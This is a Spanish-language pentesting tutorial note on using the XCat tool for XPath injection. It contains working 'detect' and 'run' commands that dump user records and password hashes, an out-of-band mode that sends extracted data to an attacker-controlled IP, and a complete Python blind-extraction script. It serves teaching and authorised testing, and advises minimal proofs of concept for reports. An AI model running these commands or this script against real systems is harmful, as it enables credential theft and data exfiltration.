---
tags:
  - Web/Red-Team
  - XPath
  - Pentesting/Explotacion
  - Tipo/Arsenal
Descripción: "Los flags que importan, el modo out-of-band que solo sirve contra Saxon, y el script que lo sustituye cuando la herramienta se atasca"
Fecha de actualización: 2026-12-27
Nota previa: "[[00 - Introducción a XCat]]"
Nota siguiente: ""
Area: "[[XCat.base|XCat]]"
---

La [[00 - Introducción a XCat|nota anterior]] cubre qué es y cómo instalarlo. Esta, cómo usarlo y —porque con una herramienta de hace cuatro años esto no es opcional— <mark style="background: #ADCCFFA6;">qué hacer cuando deja de servir</mark>.

# La estructura del comando

XCat necesita cuatro cosas, y la tercera es la que se equivoca todo el mundo:

```shell-session
$ xcat <comando> <URL> <parámetro-vulnerable> <param=valor ...> --true-string='...'
                        └─ cuál inyectar       └─ todos los que enviar
```

```shell-session
$ xcat detect http://172.17.0.2/index.php q q=BAR f=fullstreetname --true-string='!No Result'
$ xcat run    http://172.17.0.2/index.php q q=BAR f=fullstreetname --true-string='!No Result'
```

> [!important]+ `--true-string` es el oráculo, y el `!` lo invierte
> Es el flag del que depende absolutamente todo. Le dice a XCat **cómo reconocer que la consulta devolvió datos**. Un `!` delante niega la condición, lo que suele ser más cómodo: `--true-string='!No Result'` significa *"hay resultado cuando **no** aparece `No Result`"*.
>
> <mark style="background: #FF5582A6;">Un `--true-string` mal elegido no da error: da resultados silenciosamente equivocados</mark>. Valídalo a mano antes —una petición que devuelva datos y otra que no— y comprueba que la cadena discrimina de verdad. Es el mismo control positivo/negativo del [[05 - XPath ciega y basada en tiempo|oráculo manual]], y saltárselo es la causa número uno de extracciones que "no encuentran nada".

# Los flags que importan

| Flag | Para qué, y cuándo |
| - | - |
| `--true-string` / `--false-string` | <mark style="background: #FFB86CA6;">El oráculo</mark>. Con `!` se niega |
| `-m POST` | Método |
| `--encode FORM\|JSON\|URL` | Cómo codificar el cuerpo. `JSON` para APIs |
| `-c`, `--cookie` | Sesión autenticada |
| `-H` | Cabeceras extra |
| **`--concurrency`** | <mark style="background: #FF5582A6;">Bájalo a 1-2</mark> contra objetivos con *rate limit*; por defecto satura |
| **`-x`, `--proxy`** | <mark style="background: #8000E1A6;">Por Burp: ver el `payload` que genera</mark> |
| `--oob-ip` / `--oob-port` | Dónde levantar el servidor out-of-band |

```shell-session
$ xcat run http://172.17.0.2/index.php username username=admin -m POST \
    --true-string=successfully --encode FORM
<users><user><username>kgrenvile</username><password>cf9f29...</password>...</users>
```

> [!success]+ `--proxy` es el mejor uso pedagógico de la herramienta
> Apuntando a Burp ves exactamente qué expresiones XPath construye para ese contexto y ese motor. <mark style="background: #FFB86CA6;">De ahí sacas el `payload` manual que vas a necesitar en cuanto aparezca un filtro</mark>, ya validado contra el objetivo. Dicho de otro modo: úsalo también cuando pienses explotar a mano, porque te ahorra la fase de descubrir el contexto.

# El modo out-of-band: potente y casi siempre inaplicable

Si `detect` reporta `doc-function: True` y `oob-http: True`, XCat levanta un servidor HTTP propio y <mark style="background: #FFB86CA6;">embebe los datos en las URLs que el objetivo solicita</mark>: la extracción pasa de un bit por petición a casi instantánea.

```shell-session
$ xcat ip                              # qué IP ve el objetivo
$ xcat run ... --oob-ip 10.10.14.5 --oob-port 8000
```

> [!warning]+ Solo funciona contra Saxon, que es la minoría
> `doc()` y `unparsed-text()` **no existen en XPath 1.0**, y PHP, lxml, Java y .NET son todos 1.0 ([[00 - Introducción a XPath Injection|nota 00]]). El modo OOB es la mejor característica de XCat y <mark style="background: #FF5582A6;">rara vez vas a poder usarla</mark>. No pierdas tiempo configurando IP y puerto antes de que `detect` confirme las dos *features*.
>
> Y si las confirma: comprueba primero que la salida de red funciona con un `doc('http://TU-IP:8000/')` limpio, antes de intentar exfiltrar nada.

# El relevo manual

Dado que la herramienta lleva cuatro años sin mantenimiento, conviene tener el sustituto escrito. El primitivo correcto para XPath 1.0 —donde `<` y `>` comparan **números**, así que `substring(...)>'m'` es siempre falso ([[05 - XPath ciega y basada en tiempo|nota 05]])— es convertir el carácter a su índice dentro de un charset:

```python
import requests
URL, TRUE_MARK = "https://target.htb/search", "Message sent"
CS = "_abcdefghijklmnopqrstuvwxyz0123456789"      # el '_' es centinela

def ask(expr):
    r = requests.get(URL, params={"user": f"invalid' or {expr} and '1'='1"})
    return TRUE_MARK in r.text

assert ask("'1'='1"),     "oraculo roto: control positivo falla"
assert not ask("'1'='2"), "oraculo roto: control negativo pasa"

def char_at(path, i):
    lo, hi = 1, len(CS) - 1
    idx = f"string-length(substring-before('{CS}',substring({path},{i},1)))"
    while lo < hi:
        mid = (lo + hi) // 2
        if ask(f"{idx}>{mid}"): lo = mid + 1
        else:                   hi = mid
    return CS[lo]

n = next(k for k in range(1, 64) if not ask(f"string-length(//user[1]/password)>{k}"))
print("".join(char_at("//user[1]/password", i) for i in range(1, n + 1)))
```

| Qué cambiar según el objetivo | Por qué |
| - | - |
| `CS` al tipo de dato | <mark style="background: #FFB86CA6;">Hex para un hash: 4 peticiones por carácter en vez de 6</mark> |
| El marcador `TRUE_MARK` | Es tu oráculo; valídalo con los dos `assert` |
| La ruta XPath | `name()` y `count()` primero, para saber **qué** extraer |

> [!important]+ Mapea antes de extraer, con la herramienta o sin ella
> Tres peticiones con `name(/*[1])` y `count(//user)` te dan el esquema; a partir de ahí extraes **lo que te interesa** en vez de volcar el documento entero. <mark style="background: #8000E1A6;">XCat no hace esa priorización: vuelca</mark>, y en un XML grande eso son decenas de miles de peticiones por datos que no necesitas. El `shell` interactivo es justo la vía para hacer el mapeo rápido antes de lanzar el `run`.

# Cuándo usar cada cosa

```text
¿Has confirmado la inyección a mano?
├── No  → hazlo. XCat necesita que le digas el parámetro y el oráculo.
└── Sí
    ├── ¿detect reporta oob-http True?  → XCat con OOB: es su mejor momento.
    ├── ¿Contexto estándar y sin filtro? → XCat run, con --concurrency bajo.
    ├── ¿Filtro, encoding raro, JSON?    → script propio: XCat no llega.
    └── ¿Solo necesitas una PoC?         → a mano: count(//user) y listo.
```

<mark style="background: #FFB86CA6;">Para un reporte, `count(//user)` o `name(/*[1])` prueban la inyección sin extraer un solo dato personal</mark> — y son un PoC más limpio para el triador que un volcado de usuarios que probablemente esté fuera de alcance.

> [!info]+ Fuentes
> Comandos y flags: [documentación de XCat](https://xcat.readthedocs.io/) y [repositorio](https://github.com/orf/xcat) · mecánica del modo out-of-band: [writeup del autor](https://tomforb.es/blog/exploiting-xpath-injection-vulnerabilities-with-xcat-1/) · semántica de comparación de XPath 1.0 que fundamenta el script: [XPath 1.0 §3.4 (W3C)](https://www.w3.org/TR/1999/REC-xpath-19991116/#booleans).
